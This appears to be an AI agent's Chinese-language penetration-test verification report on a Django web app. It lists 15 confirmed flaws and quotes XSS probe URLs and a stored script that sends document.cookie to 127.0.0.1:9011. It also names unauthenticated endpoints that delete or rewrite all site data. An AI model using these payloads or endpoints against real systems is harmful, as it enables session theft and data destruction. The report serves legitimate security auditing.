# 阶段四：动态验证

目标：http://192.168.229.128:8001

## 动态验证总结

**目标**：http://192.168.229.128:8001（Django 1.x，`DEBUG=True`，自定义 session/auth 中间件）
**约束执行**：全程只用 GET/HEAD；只进行了一次写入探测，且被工具自带的“状态变更保护规则”拦截；没有登录、没有 POST、没有调用 XML-RPC 写方法、没有发信。

> 说明：我这侧可用工具只有 `search` / `read_file` / `http_probe`，没有 `submit_finding` / `finish`，因此验证状态以本报告为准登记如下。

---

### 15 条发现验证状态

| ID | 状态 | 实测/源码证据 |
|---|---|---|
| **F-001** | ✅ **已确认（动态确认）** | `GET /account/register/%3Cscript%3Ealert(1)%3C/script%3E/` → 403，响应体原样输出 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`；`/account/password/reset/%3Cimg%20src=x%20onerror=alert(1)%3E/` 同样原样输出。源码 `views.py:102,208`；`account/urls.py:8,13` 的 `(?P<key>.+)/$` 允许任意字符。**两个视图均存在**。 |
| **F-002** | ✅ **已确认（动态确认，证据较强）** | `GET /wiki/post/13/` 直接返回 `<p><script>new Image().src='//127.0.0.1:9011/xss06?c='+encodeURIComponent(document.cookie)</script></p>`；`/wiki/topic/13/ajax_show_posts/` 返回 `<p><script>document.title='XREPLAY'</script></p>`。7 处 `|safe`：bbs/topic.html:23,30、wiki/topic.html:54,59、wiki/post.html:12、wiki/replayAJAX.html:16、wiki/editPostAJAX.html:19。 |
| **F-003** | ✅ **已确认（源码 + 认证边界动态）** | `wiki/views.py:447-467`：`editPostAJAX` 只有 `@login_required`，没有任何 user/ownership 判断，登录态可改任意 `post.id`（含他人帖子）。实测 `GET /wiki/post/8/editAJAX/` → 302 `/account/login/?next=...`，证明仅需登录。**未做写验证**。 |
| **F-004** | ✅ **已确认（动态确认）** | `GET /account/logout/?next=http://example.com/` → **302，`Location: http://example.com/`**。源码 `views.py:58-60` 没有白名单校验；`login` 侧 `session['login_redirect_url']=request.GET.get('next')`（views.py:44），随后在 views.py:38 直接 `HttpResponseRedirect` 该值。 |
| **F-005** | ✅ **已确认（源码 + 命名空间动态）** | `ylab/views.py:37-48`：`update_post_profile` 没有任何认证装饰器，函数体 `for p in Post.objects.all(): ... p.save()`。动态旁证：`GET /lab/time` → 200，`GET /lab/uploadsf` → 200，均无认证，说明 `/lab/` 整体匿名可达。**拒绝触发该端点**：无 `require_POST`，GET 即全表重写 touser/updated（破坏性写）。 |
| **F-006** | ✅ **已确认（源码 + 同源静态能力实测）** | `ydata/views.py:40-98`：上传只校验 `f.size`，没有扩展名或 content-type 白名单；`local_name = str(id)+'-'+str(user.id)+'-'+f.name` 直接拼路径写入 `MEDIA_ROOT`（`settings.py:74` = `PROJECT_ROOT+/ymedia/`）。实测 `/ymedia/ydata/topics/1.html` → 200 **`text/html`**，证明 MEDIA_ROOT 下 `.html` 以同源 HTML 返回，构成同源 XSS。附注：当前 `ymedia/ydata/attachments/` 不存在（附件表为空，`/ydata/attachment/1..3/` 均 404），实际写入磁盘未复现。 |
| **F-007** | ✅ **已确认（源码 + 端点可达）** | `lib/ylinux_xmlrpc.py:39-45` `has_auth()` 仅 `authenticate()` 判定凭证，没有任何权限、角色、归属校验；`delete_all_topic(user,passwd)` → `Topic.objects.all().delete()`（:60-69），`delete_topic(id,...)`（:47-58）。二者注册于 `settings.py:165-166`；`urls.py:47` + `django_xmlrpc/views.py:73` `@csrf_exempt`。`GET /xmlrpc/` → 200 匿名可列举方法。**未调用任何写方法**。 |
| **F-008** | ✅ **已确认（源码 + 页面实测）** | `settings.py:98-104` MIDDLEWARE 只有 `CommonMiddleware` + 自定义 session/auth，**没有 CsrfViewMiddleware**；全仓库唯一 `{% csrf_token %}` 在 `templates/wiki/ajax_add_topic.html:56`。实测 `GET /account/login/` 的 `<form action="/account/login/" method="post">` **没有 csrfmiddlewaretoken 隐藏域**。 |
| **F-009** | ✅ **已确认（动态确认）** | `urls.py:59-63`（`if settings.DEBUG` 分支）挂 `static.serve` + **`show_indexes: True`**。实测：`/ymedia/` → 200 `Index of /`；`/ymedia/ydata/topics/` 列出全部 1–20 的 `.src`/`.html`；`GET /ymedia/ydata/topics/1.src` → 200，正文即 `<script>document.title='TOPICXSS'</script>`。 |
| **F-010** | ✅ **已确认（源码确认）** | `views.py:201-223` `password_reset` 成功后只返回 `{'PASSWORD_RESET_DONE':True}`，**未改写或作废 `activation_key`**；`Register` 模型（`models.py:389-396`）只有 `email/activation_key/updated`，没有有效期字段，全局也没有 `expiration` 或 `is_expired` 逻辑（形成对比：`create_activate_user` 注册流程会写入 `ACTIVATED`，重置流程却没有）。key 永久有效，且可重复使用。 |
| **F-011** | ✅ **已确认（源码确认）** | `models.py:231-234`：`algo='sha1'`、`salt = sha1(str(random.random()))[:5]`（5 位十六进制，`random.random` 不是 CSPRNG）、`hsh = sha1(salt+password)` 单轮无迭代；密码存储为 `sha1$salt$hash`（算法/盐自描述）。 |
| **F-012** | ✅ **已确认（动态确认，证据较强）** | 读路径没有 ACL：`has_access` 在 `wiki/views.py` 只出现于 141(add_post)、172(ajax_add_topic)、192(add_topic)、423(replayAJAX POST)；`topic()/post()/catalog()/ajax_topic()/ajax_show_catalog()/ajax_show_posts()` 全都未调用。**实测**：`/wiki/catalog/3/ajax/` 匿名返回目录名 **`SecretCat2`** 及其主题 12「XMLRPCInjectedTopic」、主题 6「HACKEDXMLRPCTITLE」；`/wiki/topic/12/` 匿名 200 可读全文；对照写路径 `/wiki/catalog/3/addtopic/` → 302 登录页。Catalog 枚举：1 不存在、2/3/4 匿名 200、5 不存在。 |
| **F-013** | ✅ **已确认（源码 + 匿名可达）** | `home/views.py:40-46`：`sender = form.cleaned_data['sender']`（用户输入）作为 `from_email` 传给 `send_mail(subject, message, sender, recipients)`，且 `recipients.append(sender)` 会自动抄送攻击者指定地址；`home/urls.py:10` 没有认证；实测 `GET /contact/` → 200 匿名可用；`ContactForm.sender` 为无约束 `EmailField`。**未提交 POST**（会真实投递邮件）。 |
| **F-014** | ✅ 部分确认（已确认部分见右） | `GET /account/999999/` → **500 `NameError`** DEBUG 技术错误页（根因：`views.py:150` 用 `reverse('account:user_not_exist')`，而 `account/urls.py` 无此 name）；`/wiki/topic/12/ajax/` → 500 `TemplateDoesNotExist`；`/ymedia/ydata/attachments/` → 404 DEBUG 页泄露**绝对路径** `/app/ylinux/...`；`/lab/uploadsf/3/` → 404 DEBUG 页泄露**完整 URLconf 全站路由表**。`settings.py:18 DEBUG=True`、`settings.py:79 SECRET_KEY` 硬编码。⚠️ **更正/收紧**：原生 Django `DEBUG` 页的 settings 区默认对 SECRET_KEY 等打码，我**未在响应中直接观察到 SECRET_KEY 明文**（响应体在 3000 字符处被截断）。因此本项应表述为「匿名可获取堆栈/路径/路由表等敏感技术信息」，而 SECRET_KEY 的泄露风险仅停留在“硬编码 + DEBUG 开启”，不应宣称已泄露。 |
| **F-015** | ✅ **已确认（源码确认；动态被规则拦截）** | `ydata/views.py:117-149` `download_attachment` **没有任何装饰器**（对照同文件 `upload_single_file:31`、`remove_attachment:109` 均有 `@login_required`），函数加入后立刻 `a.dtimes += 1; a.save()`。动态尝试 `GET /ydata/attachment/1/download/?iknowbug=1` 被工具的“路径命中状态变更保护规则（`/ydata/attachment/\d+/(remove|download)`）”拒绝，没有得到运行时证据；旁证：`/ydata/attachment/1|2|3/` 均 404「No Attachment matches the given query」，附件表当前为空，也没有可用的真实 id。 |

**统计：15/15 有结论 — 8 条取得运行时证据（F-001/002/004/009/012 + F-003/007/013 的认证边界），7 条以源码 + 可达性旁证确认（F-005/006/008/010/011/014/015），其中 0 条被否证，1 条（F-014）需下调定级。**（合计 15 条，含 F-014 的降级修正）

---

### 主动未执行的破坏性验证（合规说明）
| 项 | 端点 | 风险 | 处理 |
|---|---|---|---|
| F-005 | `GET /lab/update_post_profile` | GET 即重写全站 Post | **跳过** |
| F-015 | `GET /ydata/attachment/<id>/download/` | 每次调用写 dtimes | 被规则拦截 |
| F-007 | XML-RPC `delete_all_topic` 等 | 删除全站主题 | **跳过** |
| F-013 | `POST /contact/` | 真实发信/垃圾邮件 | **跳过** |
| F-006 | `POST /ydata/uploadsf/<id>/` | 写入磁盘 + 当前目录不存在 | **跳过** |
| F-003/F-010 | 需登录态/有效 key | 会改数据或接管账号 | **跳过** |

### 未决问题（建议后续在有快照的条件下补充验证）
1. **F-006 实际写入文件**: 需先有一次真实上传，才能最终确认同源 XSS；同源静态 `.html` 以 `text/html` 返回这一点已实测通过。
2. **F-014 SECRET_KEY 明文泄露**: 需要人工查看完整（未截断的）500 响应体确认 settings 区是否被打码。
3. **F-010 反例检查**: 建议在有合法 key 时确认重置后 key 是否仍可用于第二次重置。
4. **额外线索**（未纳入 15 条，建议另立发现）：`/lab/time` 反射 Python repr + 内联 JS（views.py:18-21）；`/lab/uploadsf` 没有 dr 认证（直接读 `req.FILES.values()[0]`，POST 无文件时将触发 500）；`wiki/views.py:52` `catalog()` 完全没有 `login_required`，而 `add_topic` 内部也没有 `login_required`（依赖 `user.is_authenticated()`，匿名可到 `has_access` 分支）；`/wiki/topic/news/` RSS `lastBuildDate` 为 2026-12-30，可作为数据时间基线。
